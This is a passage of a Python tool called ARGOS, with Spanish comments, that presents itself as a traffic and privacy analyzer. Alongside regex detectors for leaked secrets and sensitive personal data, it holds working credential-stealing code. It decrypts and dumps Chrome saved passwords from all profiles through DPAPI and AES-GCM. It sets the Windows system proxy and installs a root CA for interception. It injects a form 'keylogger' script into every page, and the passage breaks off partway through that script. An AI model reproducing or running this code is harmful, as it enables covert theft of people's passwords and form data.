        _n += 1
    if _n:
        print(f"  {R}{B}[APIS] {_n} uso(s) real(es) de APIs sensibles por el objetivo{X}")
    else:
        print(f"  {C}[APIS] Contadores leídos: {len(_data)} claves, ninguna sensible (fetch/XHR solo → api_calls.txt){X}")


def generate_page_env(session_dir=None):
    """Vuelca la sonda de entorno a page_env.txt (+ JSON crudo)."""
    if session_dir is None:
        session_dir = OUTPUT_DIR
    if not _PAGE_ENV:
        return
    for path in [OUTPUT_DIR, session_dir]:
        try:
            (path / "page_env.json").write_text(json.dumps(_PAGE_ENV, indent=2), encoding="utf-8")
        except Exception:
            pass
        with open(path / "page_env.txt", "w", encoding="utf-8") as fh:
            fh.write(f"ARGOS — ENTORNO DE LA PÁGINA  ({datetime.now().strftime('%Y-%m-%d %H:%M')})\n")
            fh.write("=" * 70 + "\n\n")
            fh.write("PERMISOS DEL NAVEGADOR HACIA EL OBJETIVO\n" + "-" * 60 + "\n")
            for p in _PAGE_ENV.get("permissions", []):
                estado = {"granted": "[CONCEDIDO]", "denied": "[denegado]",
                          "prompt": "[pendiente]", "unsupported": "[no soporta]"}.get(p.get("state"), f"[{p.get('state','?')}]")
                fh.write(f"  {estado:<12} {p.get('name','?')}\n")
            fh.write("\nSERVICE WORKERS REGISTRADOS\n" + "-" * 60 + "\n")
            sws = _PAGE_ENV.get("service_workers") or []
            if not sws:
                fh.write("  Ninguno.\n")
            for sw in sws:
                fh.write(f"  scope : {sw.get('scope','?')}\n")
                fh.write(f"  script: {sw.get('script','?')}\n")
            fh.write("\nIFRAMES\n" + "-" * 60 + "\n")
            ifs = _PAGE_ENV.get("iframes") or []
            if not ifs:
                fh.write("  Ninguno.\n")
            cross_n = sum(1 for i in ifs if i.get("cross_origin"))
            fh.write(f"  {len(ifs)} iframe(s), {cross_n} cross-origin\n")
            for i in ifs:
                tag = "cross-origin" if i.get("cross_origin") else "same-origin"
                fh.write(f"  [{tag:^11}] {i.get('src','(vacío)')}\n")
            fh.write("\nWEBRTC (leak IP via STUN)\n" + "-" * 60 + "\n")
            wr = _PAGE_ENV.get("webrtc")
            if wr:
                for ip in wr:
                    fh.write(f"  IP candidata: {ip}\n")
            else:
                fh.write("  Sin candidatas (STUN bloqueado o RTCPeerConnection no disponible)\n")

# ╔═══════════════════════════════════════════════════════════════╗
# ║  ⚠️  PARTE CRÍTICA 2: Patrones con contexto                ║
# ║  ──────────────────────────────────────────────────────────── ║
# ║  Por qué importa:                                            ║
# ║  Un patrón sin contexto es solo texto. "password=hola123"    ║
# ║  en un POST de login es credencial propia (TÚ la pusiste).   ║
# ║  Pero "password" en una RESPUESTA de API es credencial        ║
# ║  EXPUESTA — el servidor está devolviendo datos que no debe.  ║
# ║  El contexto (dónde aparece) cambia completamente el peligro.║
# ║                                                               ║
# ║  Qué pasa sin esto: Todo tiene score 10 y no puedes           ║
# ║  priorizar qué es realmente peligroso vs ruido.               ║
# ╚═══════════════════════════════════════════════════════════════╝

# Valores que son labels, no secrets reales — descartar en el escaneo
PASSWORD_LABEL_WORDS = {
    "password", "contraseña", "contrasena", "passwd", "pwd", "secret",
    "credential", "contraseÑa", "password*", "••••••••", "********",
    "******", "placeholder", "default", "null", "undefined", "true", "false",
}

# ── Prioridad de patrones para resolver conflictos ──
# Si un valor coincide con varios patrones, se usa el de mayor prioridad (número menor)
PATTERN_PRIORITY = {
    "private_key": 1,
    "password_in_response": 2,
    "credit_card": 3,
    "aws_key": 4,
    "jwt_in_response": 5,
    "api_key_exposed": 6,
    "hiv_status_exfil": 7,
    "sexual_orientation_exfil": 8,
    "ethnicity_exfil": 9,
    "stripe_key": 10,
    "oauth_refresh_token": 11,
    "iban_es": 12,
    "dni_nie_es": 13,
    "sendgrid_key": 14,
    "twilio_sid": 15,
    "gcp_api_key": 16,
    "session_cookie": 17,
    "bearer_in_request": 18,
    "api_key_sent": 19,
    "password_in_request": 20,
    "phone_es": 21,
    "email": 22,
    "ip_address": 23,
    "eth_wallet": 24,
    "btc_wallet": 25,
    "precise_location_exfil": 26,
    "adtech_tracker": 27,
}

PATTERNS = [
    # ── Credenciales en RESPUESTA (lo más grave) ──
    {
        "id": "password_in_response",
        "label": "Contraseña en RESPUESTA",
        "score": 10,
        "severity": "critical",
        "context": "response",
        "regex": re.compile(
            r'(?i)"(?:password|passwd|pwd|secret|credential)"\s*:\s*"([^"]{3,64})"',
        ),
        "explain": "El servidor devuelve contraseñas en claro. Nunca debería pasar.",
    },
    # ── Credenciales en POST (tuyas, no del objetivo) ──
    {
        "id": "password_in_request",
        "label": "Contraseña en petición (propia)",
        "score": 4,
        "severity": "info",
        "context": "own",
        "regex": re.compile(
            r'(?i)(?:^|&|,|"|\s)(?:password|passwd|pwd|pass)\s*[=:]\s*"?([^"&\s,]{3,64})',
        ),
        "explain": "TÚ estás enviando esto. No es un hallazgo, es tu sesión.",
    },
    # ── Claves privadas (siempre graves) ──
    {
        "id": "private_key",
        "label": "Clave privada expuesta",
        "score": 10,
        "severity": "critical",
        "context": "response",
        "regex": re.compile(r'-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----'),
        "explain": "Clave privada en tráfico. Si es del servidor, es crítica.",
    },
    # ── JWT/Bearer en RESPUESTA (token del servidor) ──
    {
        "id": "jwt_in_response",
        "label": "JWT en respuesta",
        "score": 8,
        "severity": "high",
        "context": "response",
        "regex": re.compile(
            r'eyJ[A-Za-z0-9+/=_-]{10,}\.[A-Za-z0-9+/=_-]{10,}\.[A-Za-z0-9+/=_-]{10,}',
        ),
        "explain": "Token JWT devuelto por el servidor. Si no expira o no firma, es explotable.",
    },
    # ── Bearer en petición (TU token) ──
    {
        "id": "bearer_in_request",
        "label": "Bearer Token (propio)",
        "score": 3,
        "severity": "info",
        "context": "own",
        "regex": re.compile(r'[Bb]earer\s+([A-Za-z0-9\-._~+/]{20,})'),
        "explain": "Token que TÚ envías. No es un hallazgo del objetivo.",
    },
    # ── API keys en respuesta ──
    {
        "id": "api_key_exposed",
        "label": "API Key expuesta",
        "score": 9,
        "severity": "high",
        "context": "response",
        "regex": re.compile(
            r'(?i)"(?:api_key|apikey|api-key|secret_key|client_secret|app_secret)"\s*:\s*"([A-Za-z0-9\-._~+/]{16,})"',
        ),
        "explain": "Clave de API en tráfico de respuesta. Alguien filtró esto.",
    },
    # ── API keys en petición (tu clave) ──
    {
        "id": "api_key_sent",
        "label": "API Key en petición (propia)",
        "score": 3,
        "severity": "info",
        "context": "own",
        "regex": re.compile(
            r'(?i)(?:x-api-key|x-auth-token|api[-_]key|apikey)\s*[=:]\s*([A-Za-z0-9\-._~+/]{16,})',
        ),
        "explain": "Clave que TÚ envías. No es del objetivo.",
    },
    # ── Cookies de sesión ──
    {
        "id": "session_cookie",
        "label": "Cookie de sesión",
        "score": 3,
        "severity": "low",
        "context": "own",
        "regex": re.compile(
            r'(?i)(?:session(?:id)?|auth_token|access_token|sid)\s*=\s*([A-Za-z0-9\-._~+/%]{16,})',
        ),
        "explain": "Cookie de sesión detectada en tráfico HTTP. Ver sección COOKIES para análisis de flags y criticidad.",
    },
    # ── Tarjetas de crédito ──
    {
        "id": "credit_card",
        "label": "Número de tarjeta",
        "score": 10,
        "severity": "critical",
        "context": "response",
        "regex": re.compile(
            r'(?<!\d)(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13})(?!\d)',
        ),
        "explain": "Número de tarjeta en tráfico. Violación directa de PCI-DSS.",
    },
    # ── AWS keys ──
    {
        "id": "aws_key",
        "label": "AWS Access Key",
        "score": 10,
        "severity": "critical",
        "context": "any",
        "regex": re.compile(r'(?:AKIA|ASIA|AROA|AIDA)[A-Z0-9]{16}'),
        "explain": "Clave AWS expuesta. Con ella, acceso completo a infraestructura.",
    },
    # ── PII: teléfonos — DESACTIVADO: demasiados falsos positivos (IDs, TTLs, cualquier número de 9 dígitos) ──
    # {
    #     "id": "phone_es",
    #     "label": "Teléfono ES",
    #     "score": 6,
    #     "severity": "medium",
    #     "context": "response",
    #     "regex": re.compile(r'(?<!\d)(?:\+34|0034)?[6789]\d{8}(?!\d)'),
    #     "explain": "Teléfono español en datos del servidor. PII expuesta.",
    # },
    # ── PII: emails ──
    {
        "id": "email",
        "label": "Email",
        "score": 5,
        "severity": "medium",
        "context": "response",
        "regex": re.compile(r'[a-zA-Z0-9._%+\-]{3,}@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}'),
        "explain": "Email en datos del servidor. PII que puede usarse para phishing.",
    },
    # ── Datos sensibles de apps (orientación, VIH, etnia, GPS) ──
    # Como lo que Grindr enviaba a MoPub/Apptimize sin consentimiento válido.
    {
        "id": "hiv_status_exfil",
        "label": "Estado serológico VIH exfiltrado",
        "score": 10,
        "severity": "critical",
        "context": "response",
        "regex": re.compile(
            r'(?i)"(?:hiv[_\s]?status|hiv[_\s]?test[_\s]?date|serostatus)"\s*:\s*"[^"]{1,50}"',
        ),
        "explain": "Estado serológico VIH enviado en tráfico. Violación directa de GDPR Art.9 (datos sensibles).",
    },
    {
        "id": "sexual_orientation_exfil",
        "label": "Orientación sexual exfiltrada",
        "score": 10,
        "severity": "critical",
        "context": "response",
        "regex": re.compile(
            r'(?i)"(?:orientation|sexual[_\s]?orientation|gender[_\s]?identity|interested[_\s]?in)"\s*:\s*"[^"]{1,50}"',
        ),
        "explain": "Orientación sexual enviada en tráfico. Dato sensible bajo GDPR Art.9. Como el caso Grindr/MoPub.",
    },
    {
        "id": "ethnicity_exfil",
        "label": "Etnia exfiltrada",
        "score": 10,
        "severity": "critical",
        "context": "response",
        "regex": re.compile(
            r'(?i)"(?:ethnicity|race|ethnic[_\s]?group|skin[_\s]?tone)"\s*:\s*"[^"]{1,50}"',
        ),
        "explain": "Etnia enviada en tráfico. Dato sensible bajo GDPR Art.9. Grindr enviaba esto a terceros.",
    },
    {
        "id": "precise_location_exfil",
        "label": "Ubicación precisa (GPS) a terceros",
        "score": 8,
        "severity": "high",
        "context": "response",
        "regex": re.compile(
            r'(?i)"(?:lat(?:itude)?|lng|lon(?:gitude)?|geo[_\s]?lat|geo[_\s]?lng|precise[_\s]?loc)"\s*:\s*-?\d{1,3}\.\d{1,8}',
        ),
        "explain": "Coordenadas GPS precisas en tráfico. Si va a terceros, tracking de ubicación sin consentimiento.",
    },
    {
        "id": "adtech_tracker",
        "label": "Envío de datos a adtech/tracker",
        "score": 7,
        "severity": "high",
        "context": "any",
        "regex": re.compile(
            r'(?i)(?:mopub|apptimize|localytics|adcolony|smaato|openx|appnexus|xandr|branch\.io|adjust|appsflyer|kochava|singular|tenjin)'
        ),
        "explain": "Tráfico hacia plataforma de adtech. Verificar si envía datos sensibles (VIH, orientación, GPS).",
    },
    # ── IBAN español ──
    {
        "id": "iban_es",
        "label": "IBAN español",
        "score": 9,
        "severity": "high",
        "context": "response",
        "regex": re.compile(r'\bES\d{2}\s?\d{4}\s?\d{4}\s?\d{4}\s?\d{4}\s?\d{4}\b'),
        "explain": "IBAN español en tráfico. Cuenta bancaria expuesta — PII financiera crítica.",
    },
    # ── DNI/NIE español ──
    {
        "id": "dni_nie_es",
        "label": "DNI/NIE español",
        "score": 9,
        "severity": "high",
        "context": "response",
        "regex": re.compile(r'\b(\d{8}[A-HJ-NP-TV-Z]|[XYZ]\d{7}[A-HJ-NP-TV-Z])\b', re.IGNORECASE),
        "explain": "DNI/NIE español en tráfico. Identidad personal expuesta — GDPR Art.6.",
    },
    # ── Direcciones IP en payloads ──
    {
        "id": "ip_address",
        "label": "Dirección IP",
        "score": 4,
        "severity": "low",
        "context": "response",
        "regex": re.compile(r'\b(?:(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\b'),
        "explain": "IP en datos del servidor. Puede ser IP real del usuario (geolocalización posible).",
    },
    # ── OAuth2 refresh tokens ──
    {
        "id": "oauth_refresh_token",
        "label": "OAuth Refresh Token",
        "score": 9,
        "severity": "high",
        "context": "response",
        "regex": re.compile(
            r'(?i)"(?:refresh[_\s]?token|refresh_token)"\s*:\s*"([A-Za-z0-9\-._~+/]{40,})"',
        ),
        "explain": "Refresh token OAuth2 en tráfico. Permite renovar access tokens indefinidamente.",
    },
    # ── Google Cloud API keys ──
    {
        "id": "gcp_api_key",
        "label": "Google Cloud API Key",
        "score": 8,
        "severity": "high",
        "context": "any",
        "regex": re.compile(r'\bAIza[0-9A-Za-z\-_]{35}\b'),
        "explain": "Clave API de Google Cloud expuesta. Puede permitir acceso a APIs (Maps, Translate, etc.).",
    },
    # ── Stripe keys ──
    {
        "id": "stripe_key",
        "label": "Stripe API Key",
        "score": 9,
        "severity": "critical",
        "context": "any",
        "regex": re.compile(r'\b(sk|pk)_(test|live)_[0-9a-zA-Z]{24,}\b'),
        "explain": "Clave Stripe expuesta. sk_live = acceso total a cobros y reembolsos.",
    },
    # ── SendGrid API keys ──
    {
        "id": "sendgrid_key",
        "label": "SendGrid API Key",
        "score": 8,
        "severity": "high",
        "context": "any",
        "regex": re.compile(r'\bSG\.[A-Za-z0-9_\-]{22}\.[A-Za-z0-9_\-]{43}\b'),
        "explain": "Clave SendGrid expuesta. Permite enviar emails como cualquier dominio verificado.",
    },
    # ── Twilio Account SID ──
    {
        "id": "twilio_sid",
        "label": "Twilio Account SID",
        "score": 8,
        "severity": "high",
        "context": "any",
        "regex": re.compile(r'\bAC[a-f0-9]{32}\b'),
        "explain": "Account SID de Twilio expuesto. Junto con Auth Token, acceso completo a SMS/llamadas.",
    },
    # ── Ethereum wallet addresses ──
    {
        "id": "eth_wallet",
        "label": "Wallet Ethereum",
        "score": 7,
        "severity": "medium",
        "context": "response",
        "regex": re.compile(r'\b0x[0-9a-fA-F]{40}\b'),
        "explain": "Dirección de wallet Ethereum en tráfico. PII financiera — puede vincularse a identidad.",
    },
    # ── Bitcoin addresses ──
    {
        "id": "btc_wallet",
        "label": "Wallet Bitcoin",
        "score": 7,
        "severity": "medium",
        "context": "response",
        "regex": re.compile(r'\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b'),
        "explain": "Dirección Bitcoin en tráfico. PII financiera — puede vincularse a identidad.",
    },
]


# ════════════════════════════════════════════════════════════════
# ╔═══════════════════════════════════════════════════════════════╗
# ║  PROXY MODE — mitmproxy como interceptor del sistema         ║
# ╚═══════════════════════════════════════════════════════════════╝
# ════════════════════════════════════════════════════════════════

try:
    import mitmproxy as _mitmproxy_pkg
    _MITMDUMP_BIN = shutil.which("mitmdump") or shutil.which("mitmdump.exe")
    MITMPROXY_AVAILABLE = False
    MITMPROXY_ERROR = ""
    if _MITMDUMP_BIN:
        # Test real: lanzar mitmdump --version y ver si responde sin crash
        try:
            _test_result = subprocess.run(
                [_MITMDUMP_BIN, "--version"],
                capture_output=True, text=True, timeout=15
            )
            MITMPROXY_AVAILABLE = _test_result.returncode == 0
            if not MITMPROXY_AVAILABLE:
                _test_err = _test_result.stderr[:300] if _test_result.stderr else _test_result.stdout[:300]
                if "bcrypt" in _test_err.lower() or "passlib" in _test_err.lower():
                    MITMPROXY_ERROR = "bcrypt roto — pip install bcrypt==4.0.1"
                else:
                    MITMPROXY_ERROR = f"mitmdump crashea (exit {_test_result.returncode})"
                print(f"  [PROXY] {MITMPROXY_ERROR}")
        except (subprocess.TimeoutExpired, OSError) as _e:
            MITMPROXY_AVAILABLE = False
            MITMPROXY_ERROR = f"mitmdump no arranca: {_e}"
            print(f"  [PROXY] {MITMPROXY_ERROR}")
    else:
        MITMPROXY_ERROR = "no instalado — pip install mitmproxy"
except ImportError:
    MITMPROXY_AVAILABLE = False
    MITMPROXY_ERROR = "no instalado — pip install mitmproxy"
    _MITMDUMP_BIN = None

_proxy_prev: dict = {}   # estado anterior del proxy del sistema

# Plantilla del addon que escribe en la cola JSONL
_PROXY_ADDON_TEMPLATE = '''\
# Auto-generado por ARGOS — no editar manualmente
import json, os, re, threading
from mitmproxy import http
from urllib.parse import urlparse

_QUEUE   = r"{queue_path}"
_FILTER  = "{domain_filter}"
_MNR     = r"{mnr_path}"      # reglas Match&Replace (JSON, editables desde el GUI)
_MNR_ST  = [-1.0]             # mtime de la última carga (recarga en caliente)
_MNR_R   = []                 # reglas activas
_LOCK    = threading.Lock()
_REQ_H   = {{"cookie","authorization","x-auth-token","x-api-key",
              "x-access-token","x-session-token","x-csrf-token"}}
_RESP_H  = {{"set-cookie","x-auth-token","x-access-token"}}
_NOISE_EXT = {{".svg", ".css", ".png", ".jpg", ".jpeg", ".gif",
               ".woff", ".woff2", ".ttf", ".eot", ".ico", ".webp",
               ".mp4", ".mp3", ".webm", ".pdf", ".zip", ".gz"}}
# .map quitado (v3.2): los source maps de producción exponen el fuente original.

def _is_noise(url):
    """Salta URLs con extensiones de contenido no escaneable (imágenes, CSS, fonts...)."""
    try:
        path = urlparse(url).path.lower()
        return any(path.endswith(ext) for ext in _NOISE_EXT)
    except Exception:
        return False

def _push(source, text, url, is_resp, content_type=""):
    entry = json.dumps({{"source": source, "text": text[:8192],
                          "url": url, "is_response": is_resp,
                          "content_type": content_type}})
    with _LOCK:
        with open(_QUEUE, "a", encoding="utf-8") as fh:
            fh.write(entry + "\\n")

def _mnr_load():
    """Carga mnr_rules.json si cambió (el GUI lo edita en caliente)."""
    try:
        mt = os.path.getmtime(_MNR)
    except OSError:
        _MNR_R[:] = []
        return
    if mt == _MNR_ST[0]:
        return
    _MNR_ST[0] = mt
    try:
        with open(_MNR, encoding="utf-8") as fh:
            data = json.load(fh)
        _MNR_R[:] = [r for r in (data or []) if r.get("enabled", True)
                     and r.get("match")]
    except Exception:
        _MNR_R[:] = []

def _mnr_sub(text, pattern, repl):
    try:
        return re.sub(pattern, repl, text)
    except re.error:
        return text

def _mnr_apply_headers(hdrs, rules):
    """Reglas de cabecera: match regex sobre el VALOR de cada header."""
    n = 0
    for r in rules:
        for k in list(hdrs.keys()):
            v = hdrs[k]
            v2 = _mnr_sub(v, r.get("match", ""), r.get("replace", ""))
            if v2 != v:
                hdrs[k] = v2
                n += 1
    return n

def _mnr_apply_body(content, rules):
    """Reglas de body: devuelve el nuevo body (str) o None si no cambia."""
    if not content:
        return None
    text = content.decode("utf-8", errors="ignore")
    out = text
    for r in rules:
        out = _mnr_sub(out, r.get("match", ""), r.get("replace", ""))
    return out if out != text else None

class ArgosAddon:
    def request(self, flow: http.HTTPFlow):
        # ── Match&Replace (fase request) — solo tráfico en scope ──
        url = flow.request.pretty_url
        if _FILTER and _FILTER.lower() not in url.lower():
            return
        _mnr_load()
        if not _MNR_R:
            return
        _mnr_apply_headers(flow.request.headers, [r for r in _MNR_R if r.get("loc") == "req_header"])
        new_body = _mnr_apply_body(flow.request.content, [r for r in _MNR_R if r.get("loc") == "req_body"])
        if new_body is not None:
            flow.request.text = new_body

    def response(self, flow: http.HTTPFlow):
        url = flow.request.pretty_url
        if _FILTER and _FILTER.lower() not in url.lower():
            return
        # ── Match&Replace (fase response) — se aplica ANTES de capturar,
        # así la cola refleja el tráfico modificado (igual que Burp) ──
        _mnr_load()
        if _MNR_R:
            _mnr_apply_headers(flow.response.headers, [r for r in _MNR_R if r.get("loc") == "resp_header"])
            new_body = _mnr_apply_body(flow.response.content, [r for r in _MNR_R if r.get("loc") == "resp_body"])
            if new_body is not None:
                flow.response.text = new_body
        ct = flow.response.headers.get("content-type", "")
        for k, v in flow.request.headers.items():
            if k.lower() in _REQ_H:
                _push(f"PROXY REQ [{{k}}]", f"{{k}}: {{v}}", url, False)
        if flow.request.content:
            body = flow.request.content.decode("utf-8", errors="ignore")
            if body:
                _push("PROXY POST body", body, url, False)
        for k, v in flow.response.headers.items():
            if k.lower() in _RESP_H:
                _push(f"PROXY RESP [{{k}}]", f"{{k}}: {{v}}", url, True, content_type=ct)
        # Body: solo si la URL no es ruido (SVG, CSS, imágenes...)
        if flow.response.content and not _is_noise(url):
            body = flow.response.content.decode("utf-8", errors="ignore")
            if body:
                _push("PROXY RESP body", body, url, True, content_type=ct)

    def websocket_message(self, flow: http.HTTPFlow):
        # Frames de WebSocket — Discord, Slack, Teams, etc.
        if not hasattr(flow, "websocket") or not flow.websocket:
            return
        url = flow.request.pretty_url
        if _FILTER and _FILTER.lower() not in url.lower():
            return
        msg = flow.websocket.messages[-1] if flow.websocket.messages else None
        if not msg:
            return
        try:
            # mitmproxy 10+: msg.text (str) o msg.content (bytes)
            if hasattr(msg, "text") and msg.is_text:
                text = msg.text
            elif hasattr(msg, "content"):
                content = msg.content
                text = content if isinstance(content, str) else content.decode("utf-8", errors="ignore")
            else:
                return
            if len(text) < 5:
                return
            source = "WS PROXY send" if msg.from_client else "WS PROXY recv"
            _push(source, text, url, not msg.from_client)
        except Exception:
            pass

addons = [ArgosAddon()]
'''


def _find_free_port(start: int = 8080) -> int:
    # Iterar desde start hacia arriba (rango relativo, no absoluto): antes era
    # range(start, 9100) que con CDP_PORT=9222 quedaba vacio y devolvia 8088.
    for port in range(start, start + 200):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            try:
                s.bind(("127.0.0.1", port))
                return port
            except OSError:
                continue
    return 8088


def _set_system_proxy(port: int) -> bool:
    try:
        import winreg, ctypes
        _KEY = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings"
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, _KEY, 0, winreg.KEY_ALL_ACCESS)
        try:
            _proxy_prev["enable"], _ = winreg.QueryValueEx(k, "ProxyEnable")
        except Exception:
            _proxy_prev["enable"] = 0
        try:
            _proxy_prev["server"], _ = winreg.QueryValueEx(k, "ProxyServer")
        except Exception:
            _proxy_prev["server"] = ""
        winreg.SetValueEx(k, "ProxyEnable", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(k, "ProxyServer", 0, winreg.REG_SZ, f"127.0.0.1:{port}")
        winreg.CloseKey(k)
        # Notificar a Windows del cambio de proxy (sin esto Chrome no lo pilla al momento)
        ctypes.windll.wininet.InternetSetOptionW(None, 39, None, 0)  # SETTINGS_CHANGED
        ctypes.windll.wininet.InternetSetOptionW(None, 37, None, 0)  # REFRESH
        return True
    except Exception as e:
        print(f"  [PROXY] Error configurando registro: {e}")
        return False


def _restore_system_proxy():
    if not _proxy_prev:
        return
    try:
        import winreg, ctypes
        _KEY = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings"
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, _KEY, 0, winreg.KEY_ALL_ACCESS)
        winreg.SetValueEx(k, "ProxyEnable", 0, winreg.REG_DWORD, _proxy_prev.get("enable", 0))
        server = _proxy_prev.get("server", "")
        if server:
            winreg.SetValueEx(k, "ProxyServer", 0, winreg.REG_SZ, server)
        winreg.CloseKey(k)
        ctypes.windll.wininet.InternetSetOptionW(None, 39, None, 0)
        ctypes.windll.wininet.InternetSetOptionW(None, 37, None, 0)
    except Exception:
        pass
    _proxy_prev.clear()


def _ensure_mitmproxy_cert() -> bool:
    flag = ARGOS_DIR / ".mitm_cert_ok"
    if flag.exists():
        return True
    cert_path = Path.home() / ".mitmproxy" / "mitmproxy-ca-cert.pem"
    if not cert_path.exists():
        # Lanzar mitmdump 2 segundos para que genere el cert
        try:
            proc = subprocess.Popen(
                [_MITMDUMP_BIN, "--listen-port", "19988", "-q"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
            time.sleep(2.5)
            proc.terminate()
            time.sleep(0.3)
        except Exception as e:
            print(f"  [PROXY] Error generando cert CA: {e}")
            return False
    if not cert_path.exists():
        return False
    if sys.platform != "win32":
        flag.touch()
        return True
    result = subprocess.run(
        ["certutil", "-addstore", "-user", "-f", "Root", str(cert_path)],
        capture_output=True, text=True, timeout=15
    )
    if result.returncode == 0 or cert_path.exists():
        flag.touch()
        return True
    return False


def _write_proxy_addon(addon_path: Path, queue_path: Path, domain_filter: str):
    content = _PROXY_ADDON_TEMPLATE.format(
        queue_path=str(queue_path).replace("\\", "\\\\"),
        domain_filter=domain_filter or "",
        mnr_path=str(argos_repeater.MNR_RULES).replace("\\", "\\\\")
    )
    addon_path.write_text(content, encoding="utf-8")


# ════════════════════════════════════════════════════════════════
# ╔═══════════════════════════════════════════════════════════════╗
# ║  CHROME SAVED PASSWORDS — DPAPI + AES-GCM                   ║
# ╚═══════════════════════════════════════════════════════════════╝
# ════════════════════════════════════════════════════════════════

def _dpapi_decrypt(data: bytes) -> bytes:
    """Windows DPAPI CryptUnprotectData — no necesita privilegios especiales."""
    if not _HAS_WINTYPES or not data:
        return b""
    class _BLOB(ctypes.Structure):
        _fields_ = [("cbData", ctypes.wintypes.DWORD),
                    ("pbData", ctypes.POINTER(ctypes.c_char))]
    # (c_char * n)(*data) crea un array C mutable — c_char_p causaría heap corruption
    buf      = (ctypes.c_char * len(data))(*data)
    blob_in  = _BLOB(len(data), buf)
    blob_out = _BLOB()
    ok = ctypes.windll.crypt32.CryptUnprotectData(
        ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out))
    if not ok:
        return b""
    result = ctypes.string_at(blob_out.pbData, blob_out.cbData)
    ctypes.windll.kernel32.LocalFree(blob_out.pbData)
    return result


def _aes_gcm_decrypt(key: bytes, encrypted: bytes) -> str:
    """Descifra contraseña Chrome 80-126 (AES-256-GCM, prefijo v10/v11).
    Chrome 127+ usa App-Bound Encryption (prefijo v20) que requiere elevation_service.exe."""
    prefix = encrypted[:3]
    if prefix == b"v20":
        # App-Bound Encryption (Chrome 127+): clave vinculada al servicio COM de Chrome.
        # Username y URL siguen expuestos; la contraseña necesita el servicio para descifrarse.
        return "[App-Bound Enc. Chrome 127+ — username y URL expuestos]"
    iv         = encrypted[3:15]
    ciphertext = encrypted[15:]
    try:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(key).decrypt(iv, ciphertext, None).decode("utf-8", errors="replace")
    except Exception:
        try:
            from Crypto.Cipher import AES
            return AES.new(key, AES.MODE_GCM, nonce=iv).decrypt_and_verify(
                ciphertext[:-16], ciphertext[-16:]).decode("utf-8", errors="replace")
        except Exception:
            return "[AES-GCM — pip install cryptography]"


def extract_chrome_passwords() -> list:
    """
    Lee Login Data de Chrome (todos los perfiles), descifra con DPAPI/AES-GCM.
    No necesita privilegios de administrador — solo acceso a la cuenta del usuario.
    """
    if sys.platform != "win32":
        return []
    chrome_dir = Path(os.environ.get("LOCALAPPDATA", "")) / "Google" / "Chrome" / "User Data"
    if not chrome_dir.exists():
        return []

    # Clave AES maestra (Local State → os_crypt.encrypted_key → DPAPI → 32 bytes AES)
    aes_key = None
    local_state = chrome_dir / "Local State"
    if local_state.exists():
        try:
            ls      = json.loads(local_state.read_text(encoding="utf-8"))
            enc_b64 = ls.get("os_crypt", {}).get("encrypted_key", "")
            if enc_b64:
                enc = base64.b64decode(enc_b64)
                if enc[:5] == b"DPAPI":
                    aes_key = _dpapi_decrypt(enc[5:]) or None
        except Exception:
            pass

    results = []
    profile_dirs = [chrome_dir / "Default"] + sorted(chrome_dir.glob("Profile *"))
    for pdir in profile_dirs:
        db_path = pdir / "Login Data"
        if not db_path.exists():
            continue
        tmp = Path(tempfile.mktemp(suffix=".db"))
        try:
            shutil.copy2(db_path, tmp)   # copia porque Chrome tiene el archivo bloqueado
            conn = sqlite3.connect(str(tmp))
            for row in conn.execute(
                "SELECT origin_url, username_value, password_value, times_used "
                "FROM logins WHERE username_value!='' OR length(password_value)>0 "
                "ORDER BY times_used DESC"
            ):
                origin_url, username, enc_pw, times_used = row
                pw = ""
                if enc_pw:
                    eb = bytes(enc_pw) if not isinstance(enc_pw, bytes) else enc_pw
                    if eb[:3] in (b"v10", b"v11", b"v20"):
                        pw = _aes_gcm_decrypt(aes_key, eb) if aes_key else "[AES-GCM — clave no obtenida]"
                    else:
                        raw = _dpapi_decrypt(eb)
                        pw  = raw.decode("utf-8", errors="replace") if raw else "[DPAPI error]"
                results.append({
                    "url":        origin_url,
                    "username":   username,
                    "password":   pw,
                    "times_used": times_used or 0,
                    "profile":    pdir.name,
                })
            conn.close()
        except Exception:
            pass
        finally:
            try: tmp.unlink()
            except Exception: pass

    return sorted(results, key=lambda x: -x["times_used"])


# ════════════════════════════════════════════════════════════════
# ╔═══════════════════════════════════════════════════════════════╗
# ║  KEYLOGGER DE FORMULARIOS — CDP Runtime injection            ║
# ╚═══════════════════════════════════════════════════════════════╝
# ════════════════════════════════════════════════════════════════

# Script inyectado en cada página nueva via addScriptToEvaluateOnNewDocument.
# Captura campos de contraseña en blur/change y cualquier submit de formulario.
# Devuelve datos via console.log con prefijo [ARGOS_KL] — CDP los recibe como
# Runtime.consoleAPICalled events sin necesitar un servidor extra.
_KEYLOGGER_JS = r"""
(function(){
  'use strict';
  var TAG='[ARGOS_KL]', seen={};
  function send(o){
    var k=o.field+':'+o.value;
    if(seen[k])return; seen[k]=1;
    console.log(TAG+JSON.stringify(o));
  }
  function capture(el){
    if(!el||!el.tagName)return;
    var t=(el.type||'').toLowerCase();
    var n=(el.name||el.id||el.placeholder||el.getAttribute('autocomplete')||'').toLowerCase();
    if(t!=='password'&&n.indexOf('pass')<0&&n.indexOf('contrase')<0&&n.indexOf('pwd')<0)return;
    if(!el.value||el.value.length<1)return;
    send({type:'field',field:el.name||el.id||'password_field',value:el.value,url:location.href});
  }
  function onSubmit(e){
    var form=e.target; if(!form||!form.elements)return;
    var data={};
    for(var i=0;i<form.elements.length;i++){
      var el=form.elements[i];
      if(el.name&&el.value) data[el.name]=el.value;
    }
    if(Object.keys(data).length>0)
      console.log(TAG+JSON.stringify({type:'submit',data:data,url:location.href}));
  }
  document.addEventListener('change',function(e){capture(e.target);},true);
  document.addEventListener('blur',  function(e){capture(e.target);},true);
  document.addEventListener('submit',onSubmit,true);
